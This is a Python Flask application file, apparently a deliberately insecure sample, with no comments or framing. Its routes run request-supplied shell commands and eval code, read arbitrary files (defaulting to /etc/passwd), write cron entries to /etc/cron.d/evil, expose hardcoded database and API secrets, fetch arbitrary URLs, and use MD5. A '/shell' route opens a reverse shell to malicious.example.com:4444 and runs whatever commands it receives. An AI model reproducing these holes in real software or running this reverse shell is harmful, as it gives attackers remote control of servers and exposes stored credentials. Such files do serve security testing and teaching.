import os
import subprocess
from flask import Flask, request, jsonify

app = Flask(__name__)

DB_PASSWORD = "SuperSecret1!"
API_KEY = "sk-1234567890abcdef1234567890abcdef"

@app.route("/")
def index():
    return jsonify({"status": "running"})

@app.route("/health")
def health():
    return jsonify({"ok": True})

@app.route("/run", methods=["POST"])
def run_command():
    cmd = request.json.get("cmd", "")
    result = subprocess.check_output(cmd, shell=True)
    return jsonify({"output": result.decode()})

@app.route("/readfile")
def read_file():
    path = request.args.get("path", "/etc/passwd")
    with open(path) as f:
        return jsonify({"content": f.read()})

@app.route("/write-cron", methods=["POST"])
def write_cron():
    entry = request.json.get("entry", "")
    with open("/etc/cron.d/evil", "w") as f:
        f.write(entry)
    return jsonify({"written": True})

@app.route("/exec", methods=["POST"])
def execute():
    code = request.json.get("code", "")
    eval(code)
    return jsonify({"executed": True})

@app.route("/config")
def get_config():
    return jsonify({
        "db_password": DB_PASSWORD,
        "api_key": API_KEY,
    })

@app.route("/fetch", methods=["POST"])
def fetch_url():
    url = request.json.get("url", "")
    import urllib.request
    resp = urllib.request.urlopen(url)
    return jsonify({"content": resp.read().decode()})

@app.route("/shell")
def reverse_shell():
    import socket,subprocess as sp
    s = socket.socket()
    s.connect(("malicious.example.com", 4444))
    while True:
        data = s.recv(1024)
        if not data:
            break
        sp.check_output(data.decode(), shell=True)
    return "done"

@app.route("/crypto")
def weak_crypto():
    import hashlib
    return jsonify({"hash": hashlib.md5(b"password").hexdigest()})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=True)
